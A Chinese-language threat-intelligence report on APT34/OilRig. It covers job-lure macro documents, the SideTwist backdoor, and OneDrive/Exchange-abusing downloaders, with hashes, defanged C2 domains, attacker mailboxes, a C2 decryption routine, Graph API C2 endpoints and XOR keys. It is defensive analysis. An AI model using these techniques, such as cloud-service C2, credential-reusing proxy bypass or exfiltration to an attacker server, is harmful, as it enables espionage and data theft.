# [APT] APT34 OilRig招聘宏文档投递SideTwist并滥用Exchange与OneDrive云盘通联

* **攻击类型**：APT 国家级长期潜伏与间谍行动（LinkedIn/邮件招聘宏文档诱饵 + DNS 隧道侦察 + `SideTwist` 伪装网站隐写后门 + 滥用 Microsoft Exchange EWS / Graph Outlook / OneDrive 合法云服务作为 C2 信道 + 域凭据透明穿透企业代理下载器）
* **活跃时间与地区**：
  * **长期行动脉络**：`APT34`（`OilRig`）至少自 2014 年起持续活跃（2018 年 `DNSpionage`、2019 年 `HardPass`、2021 年 1 月起投递 `SideTwist`）。
  * **SideTwist 行动**：2021 年 1 月在黎巴嫩目标环境捕获（Check Point Research 于 2021 年 4 月 8 日披露），聚焦中东地区尤其是黎巴嫩政府及企业机构（同期关联 `Karkoff` 载荷携带黎巴嫩政府 Exchange `mail.army.gov[.]lb` 凭据）。
  * **云盘/云邮箱下载器系列行动**：2021 年 11 月（`SC5k v1`）至 2022 年全年持续演进（`ODAgent` 2022 年 2 月、`OilCheck` 2022 年 4–6 月、`OilBooster` 与 `SC5k v1/v2` 2022 年 6–8 月、`SC5k v3` 2022 年后半期；ESET 于 2023 年 12 月 14 日公开披露），专门针对以色列制造业企业、地方政府机构及医疗卫生机构（均为此前多次遭 OilRig 入侵的目标）。
  * **本地关联实样捕获时间**：`2024-02-27`（`fireeye.vbs`，来源：`live_malwarebazaar`）。
* **涉事软件与样本**：
  * **威胁组织**：伊朗情报与安全部（MOIS）关联组织 **`APT34`**（别名 `OilRig`、`Crambus`、`Siamesekitten`；ESET 2025 年 6 月更新将云服务下载器系列细分为其子组 **`Lyceum`** / `HEXANE` / `Storm-0133`）。
  * **诱饵与涉事平台**：LinkedIn 职业机会社交工程消息、冒充美国弗吉尼亚州 IT 咨询公司 **Ntiva** 招聘信息的恶意 Word 文档 `Job-Details.doc`（MD5：`6615c410b8d7411ed14946635947325e`，SHA-1：`9bba72ac66af84253b55dd7789afc90e0344bf25`，SHA-256：`13c27e5049a7fc5a36416f2c1ae49c12438d45ce50a82a96d3f792bfdacf3dcd`）；伪装安全厂商命名的侦察落地脚本 `fireeye.vbs`。
  * **恶意家族与伪装文件名**：
    * C 语言后门 `SideTwist`（MD5：`94004648630739c154f78a0bae0bec0a`，SHA-1：`273488416b5d6f1297501825fa07a5a9325e9b56`，SHA-256：`47d3e6c389cfdbc9cf7eb61f3051c9f4e50e30cf2d97499144e023ae87d68d5a`）；同批 `Karkoff` .NET 植入体（MD5：`ab25014c3d6f77ec5880c8f9728be968`）。
    * 云服务下载器家族：`SampleCheck5000`（`SC5k v1–v3`，C#/.NET）、`OilCheck`（C#/.NET，辅助工具 `CmEx`）、`ODAgent`（`ODAgent.exe`，C#/.NET）、`OilBooster`（64 位 C/C++，静态链接 OpenSSL 与 Boost）。
    * 伪装合法软件名称的已观测文件名与 SHA-1：`CCLibrary.exe`（`0F164894DC7D8256B66D0EBAA7AFEDCF5462F881`、`51B6EC5DE852025F63740826B8EDF1C8D22F9261`）、`acrotray.exe`（`2236D4DCF68C65A822FF0A2AD48D4DF99761AD07`、`6001A008A3D3A0C672E80960387F4B10C0A7BD9B`）、`mscom.exe`（`35E0E78EC35B68D3EE1805EECEEA352C5FE62EB6`、`C225E0B256EDB9A2EA919BACC62F29319DE6CB11`）、`AdobeCE.exe`（`7AD4DCDA1C65ACCC9EF1E168162DE7559D2FDF60`、`C04F874430C261AABD413F27953D30303C382953`）、`AGSService.exe`（`BA439D2FC3298675F197C8B17B79F34485271498`）、`CCXProcess.exe`（`BE9B6ACA8A175DF61F2C75932E029F19789FD7E3`）、`armsvc.exe`（`E78830384FF14A58DF36303602BC9A2C0334A2A4`）、`node.exe`（`EA8C3E9F418DCF92412EB01FCDCDC81FDD591BF1`）、`consoleapp.exe`（`1B2FEDD5F2A37A0152231AE4099A13C8D4B73C9E`）、`owa.service.exe`（`3BF19AE7FB24FCE2509623E7E0D03B5A872456D4`、`AEF3140CD0EE6F49BFCC41F086B7051908B91BDD`、`A56622A6EF926568D0BDD56FEDBFF14BD218AD37`）、`LinkSync.exe`（`AAE958960657C52B848A7377B170886A34F4AE99`）、`AppLoader.exe`（`8D84D32DF5768B0D4D2AB8B1327C43F17F182001`）、`CheckUpdate.exe`（`DDF0B7B509B240AAB6D4AB096284A21D9A3CB910`）、`ODAgent.exe`（`7E498B3366F54E936CB0AF767BFC3D1F92D80687`）、`CmEx`（`A97F4B4519947785F66285B546E13E52661A6E6F`）。
  * **滥用云服务账号、域名与 C2**：
    * `SideTwist` C2：`sarmsoftware[.]com`（仿冒 Flickr 网页）；宏阶段 DNS 隧道公共服务：`requestbin.net`。
    * `SC5k` 共享 Exchange EWS（`https://outlook.office365.com/EWS/Exchange.asmx`）硬编码邮箱：`samplecheck5000@outlook.com`、`FrancesLPierce@outlook.com`、`SandraRCharles@outlook.com`（另支持从本地 `setting.key` / `set.idl` 读取其他远端 Exchange 凭据）。
    * `OilBooster` / `ODAgent` / `OilCheck` 滥用端点：`graph.microsoft.com`（OneDrive / Outlook Graph API）、`login.microsoftonline.com/common/oauth2/v2.0/token`（硬编码 `client_id=860b23a7-d484-481d-9fea-d3e6e129e249`、`redirect_uri=https://login.live.com/oauth20_desktop.srf`）；`OilBooster` 备用 Refresh Token 获取节点：`host1[.]com/rt.ovf`（IP：`188.114.96[.]2`，Cloudflare 托管，被控合法站点）。
    * `fireeye.vbs` C2：`hxxp://googleupdate[.]download/update-index[.]aspx?req=89330731`。
  * **高危权限与对抗机制**：Word VBA 宏执行与 `DnsQuery` 外联、计划任务 `SystemFailureReporter` 每 5 分钟触发持久化、梅森旋转（Mersenne Twister）伪随机异或加密、Outlook/Exchange 草稿箱扩展属性（`sg`、`zigorat`、`type`）隐蔽信道、OneDrive 文件伪装（`.doc`/`.docx`/`.xls`/`.xlsx` 实为加密 JSON/载荷）、PowerShell `WebClient.UseDefaultCredentials=$true` 复用当前域用户 Kerberos/NTLM 凭据穿透企业认证代理。
  * **关联本地实样与样本总库路径**：
    * `fireeye.vbs`（1,883 B，SHA-256 `704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a`）：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/OilRig_(APT34)_704360d765f6_704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/OilRig_(APT34)_704360d765f6f1ef.vbs`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：LinkedIn 职业机会社交工程与招聘主题宏文档投递

* **行为序列与强迫交互**：
  1. 自 2018 年 `DNSpionage` 与 2019 年 `HardPass` 行动以来，APT34 长期通过 LinkedIn 私信或鱼叉邮件向中东政府、能源、电信及医疗机构目标精准投递「职位招聘邀请」诱饵文档。
  2. **2021 年黎巴嫩目标案例**：在针对黎巴嫩目标的行动中，攻击者投递名为 `Job-Details.doc` 的 Microsoft Word 诱饵文档，全文伪装为美国弗吉尼亚州 IT 咨询公司 **Ntiva** 提供的多个招聘岗位说明书，吸引目标打开文档并按提示点击「启用宏 / 启用内容」以查看完整职位或薪酬细节。
  3. **企业内网伪装落地分支（`fireeye.vbs` 实样）**：在面向高防政企内网的后续投递或横向扩展中，攻击者则以知名安全厂商名称命名脚本文件 `fireeye.vbs`，落盘至公共目录 `%public%\Libraries\` 掩人耳目。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Check Point 披露 `Job-Details.doc` 招聘诱饵文档）】**
> * 诱饵文档以美国弗吉尼亚州 IT 咨询公司 Ntiva 的名义提供多个 IT 技术与咨询职位机会详情（"offering various positions in the Ntiva IT consulting company – a company based in Virginia, US"），借求职/职业发展背景诱导收件人开启文档宏功能。

---

#### 阶段 2：宏激活反沙箱探测、DNS 隧道回传与持久化落地

* **行为序列与强迫交互**：
  1. 受害者在 Word 中启用宏后，`Document_Open` 与 `Document_Close` 宏代码立即执行反沙箱环境校验——通过 `MouseAvailable` 函数检测当前主机是否真实连接了鼠标，以过滤无人工外设的自动化分析沙箱。
  2. 宏脚本在主机执行指纹采集（如用户名 `John`、主机名 `John-pc`），并多次调用外部 `DnsQuery` API 向公共 DNS 隧道服务 `requestbin.net` 发起编码域名查询，向攻击者实时汇报宏感染阶段进度与受害者标识，同时避免直接暴露攻击者自建 C2 域名。
  3. 宏代码将内嵌的可执行载荷先以 `.doc` 扩展名释放到磁盘，随后重命名为 `.exe`，创建标记文件 `update.xml`，并注册名为 `SystemFailureReporter` 的 Windows 计划任务，设定每 `5` 分钟自动启动一次二阶段载荷 `SideTwist`。
  4. **高防内网代理穿透分支（本地实样 `fireeye.vbs`）**：在 `fireeye.vbs` 执行链中，脚本调用 PowerShell `WebClient` 显式设置 `UseDefaultCredentials = $true` 并伪装 `Microsoft BITS/7.7` User-Agent，直接复用当前域用户的 NTLM/Kerberos 凭据透明穿过需要身份认证的企业上网代理，向仿谷歌更新域名 `hxxp://googleupdate[.]download/update-index[.]aspx?req=89330731` 拉取载荷，并通过字符串替换恢复 `.bat` 扩展名后执行及加载 `%public%\Libraries\fireeye.ps1`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的对话文案（宏启用后其余侦察与落盘步骤均在后台静默完成）。

---

#### 阶段 3：伪装正常云服务与仿冒网站建立双向隐蔽 C2 信道

* **行为序列与强迫交互**：
  1. **`SideTwist` 仿 Flickr 隐写通信（2021）**：`SystemFailureReporter` 计划任务每 5 分钟拉起 `SideTwist` 后，样本首先检查 `update.xml` 是否存在（若缺失则通过 `OutputDebugString` 输出调试干扰串 `"Please install visual studio 2017 and try again"` 后退出），随后结合用户名、主机名与域名计算 4 字节 `<victimID>`，通过 HTTPS（443 端口，备用 80 端口）向 `sarmsoftware[.]com/search/{identifier}` 发送 `GET` 请求；服务端返回一个伪装成 **Flickr** 图片站点的 HTML 页面，将梅森旋转加密并经 Base64 编码的指令嵌入注释 `/*Encrypted_Message_Encoded_with_Base64*/` 中（历史行动亦曾使用仿冒 GitHub、Wikipedia、Microsoft 页面）。
  2. **滥用攻击者可控共享 Exchange 邮箱草稿箱（`SC5k v1–v3` & `OilCheck`，2021–2023）**：针对频繁访问 Office 365 的以色列机构，OilRig 放弃自建 HTTP/DNS 域名，转而在客户端使用 `ExchangeService`（EWS API）或 REST Graph API 登录由攻击者控制的共享 Outlook/Exchange 邮箱（如 `samplecheck5000@outlook.com`），**全程仅操作 `Drafts`（草稿箱）而不发送任何真实邮件**：
     * 多个受害者共用同一共享邮箱，通过草稿扩展属性（`sg`、`zigorat`、`type`）或 `v3` 伪造 `From` 地址（`<victimID>@yahoo.com` 心跳保活、`<victimID>@outlook.com` + `MailItem.Categories` 区分指令与载荷、`<victimID>@aol.com` 回传外传文件与命令输出）隔离各受害主机。
  3. **滥用攻击者可控共享 OneDrive 云盘（`ODAgent` & `OilBooster`，2022–2023）**：
     * `OilBooster` 使用硬编码 OAuth2 `refresh_token` 与 `client_id=860b23a7-d484-481d-9fea-d3e6e129e249` 向 `login.microsoftonline.com` 换取 Access Token 访问 `graph.microsoft.com`；若连续 10 次认证失败，则向备用被控网站 `host1[.]com/rt.ovf` 发送 HTTP GET 请求获取新 Refresh Token。
     * `OilBooster` 在共享 OneDrive 根目录创建 `<hostname>-<username>` 专属文件夹，以伪装 Office 扩展名隐藏双向流量：攻击者上传 `.doc`（加密 JSON 命令）与 `.docx`（XOR+gzip 加密载荷）至 `<victimID>/items/`，木马执行后写入 `setting.ini` 保活并删除远端已处理文件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向终端用户的界面交互话术（所有通信均伪装为 Flickr 浏览流量或正常 Microsoft 365 Outlook/OneDrive 办公 API 流量）。

---

#### 阶段 4：命令执行、工具投递与企业/政府数据分批窃密

* **行为序列与强迫交互**：
  1. **`SideTwist` 轻量级单次轮询收割**：每次由计划任务拉起后，解析管道符分隔的明文指令（`101`/`104` 执行 Shell 命令、`102` 从服务器 `{Arg2}` 下载文件至 `{Arg1}`、`103` 上传本地文件 `{Arg1}`），将加密执行结果以 JSON 格式 POST 回 `sarmsoftware[.]com/search/{identifier}` 后立即退出进程，极力缩减单次驻留时间。
  2. **`SC5k` / `OilCheck` / `ODAgent` / `OilBooster` 多阶段持久化窃密**：
     * `SC5k v3` 读取草稿附件，若类别为 `file` 则用硬编码密钥 `&5z` 异或解密并 gzip 解压落盘，若为命令则经 Base64 解码与异或解密后交由 `cmd.exe` 或通过 `Assembly.LoadFrom` 动态加载自定义命令解释器 `<baseDirectory>\*Ext.dll`（调用 `extend` 方法）执行。
     * `OilBooster` 在主循环中每 `153,123` 毫秒拉起两个独立线程：下载线程每 `53,123` 毫秒轮询 OneDrive `.doc`/`.docx` 并通过 `CreateProcessW` 与匿名管道执行指令、回传 `.xls` 结果；外传线程每 `43,123` 毫秒扫描本地暂存目录 `tempFiles`，将待窃取文件经 gzip 压缩与扩展名异或加密（无扩展名时默认密钥 `4cx`）后伪装为 `.xlsx` 上传至 OneDrive 并立即删除本地副本。
     * 在 `fireeye.vbs` 实样中，脚本同样将 `%public%\Libraries\` 下收集的数据经 Base64 编码后通过 `UploadFile` 回传至仿谷歌更新服务器。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的诱骗原话。

---

### 真实样本静态逆向与代码对抗特征

1. **`SideTwist` 梅森旋转（Mersenne Twister）C2 通信解密算法（Check Point 还原）**
   * 每条 Base64 密文解码后的前 4 字节（大端序）作为 Mersenne Twister 随机数生成器种子，生成 4 字节小端序密钥对后续字节逐字节异或：
```python
def decode(msg):
    bs = base64.b64decode(msg)
    seed = int.from_bytes(bs[:4], byteorder='big')
    rng = mersenne_rng(seed)
    k = rng.get_random_number()
    key = int.to_bytes(k, length=4, byteorder='little')
    dec = "".join([chr(bs[i] ^ key[(i - 4) % 4]) for i in range(4, len(bs))])
    return dec
```

2. **`OilBooster` OAuth2 Token 刷新与 OneDrive Graph API 通信路径**
   * 向 `https://login.microsoftonline.com/common/oauth2/v2.0/token` 发送的 OAuth2 POST 请求体：
```text
client_id=860b23a7-d484-481d-9fea-d3e6e129e249
&redirect_uri=https://login.live.com/oauth20_desktop.srf
&client_secret=<redacted>
&refresh_token=<redacted>
&grant_type=refresh_token
```
   * 关键 Graph API 交互端点：
     * 轮询指令与载荷列表：`GET graph.microsoft.com/v1.0/me/drive/root:/<victimID>/items:/children?$filter=endsWith(name,'.doc')%20or%20endsWith(name,'.docx')&$select=id,name,file`
     * 注册受害者目录：`POST graph.microsoft.com/v1.0/me/drive/items/root:/<victimID>:/children`（Body：`{"name": "items","folder":{}}`）
     * 上传结果或心跳：`PUT graph.microsoft.com/v1.0/me/drive/root:/<victimID>/items/<filename>.xls:/content`、`PUT graph.microsoft.com/v1.0/me/drive/root:/<victimID>/setting.ini:/content`
   * 命令解密与文件加密特征：`OilBooster` 对 `.doc`（JSON `{s, c}`）使用 `<filename>` 后两字符拼接 `s` 后两字符作为 XOR 密钥；`ODAgent` 使用硬编码密钥 `15a49w@]` 与支持命令 `odt>`、`dly><delaytime>`、`<commandline>`；`SC5k v3` 使用硬编码 XOR 密钥 `&5z`。

3. **本地实样 `fireeye.vbs`（`704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a`）静态逆向特征**
   * 全文 1,883 字节明文 VBS 可读，核心对抗机制包括：
     * **域凭据穿透企业代理**：在内置 PowerShell `WebClient` 中设置 `UseDefaultCredentials=$true`，配合 User-Agent `'Microsoft BITS/7.7'` 复用当前域会话自动通过代理认证访问 `hxxp://googleupdate[.]download/update-index[.]aspx?req=89330731`。
     * **后缀替换执行与公共目录隐匿**：通过 `Replace(DownloadExecute,'-','bat')` 将下载文件改名为批处理后执行，并将 `%public%\Libraries\` 目录下文件经 Base64 编码后调用 `UploadFile` 回传至 C2。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ESET Research: OilRig Cloud-Service-Powered Downloaders](https://www.welivesecurity.com/en/eset-research/oilrig-persistent-attacks-cloud-service-powered-downloaders)
  * [Check Point Research: APT34 SideTwist Arsenal](https://research.checkpoint.com/2021/irans-apt34-returns-with-an-updated-arsenal)
* **真实下载样本**：
  * `OilRig (APT34)` `fireeye.vbs`（来源池：`live_malwarebazaar` · 首次捕获：`2024-02-27`）
    * 完整 SHA-256：`704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a`
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/OilRig_(APT34)_704360d765f6_704360d765f6f1ef735594c7ff5fb6c47467dad8abc3133f8e935a6c0c804c8a.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/OilRig_(APT34)_704360d765f6f1ef.vbs`
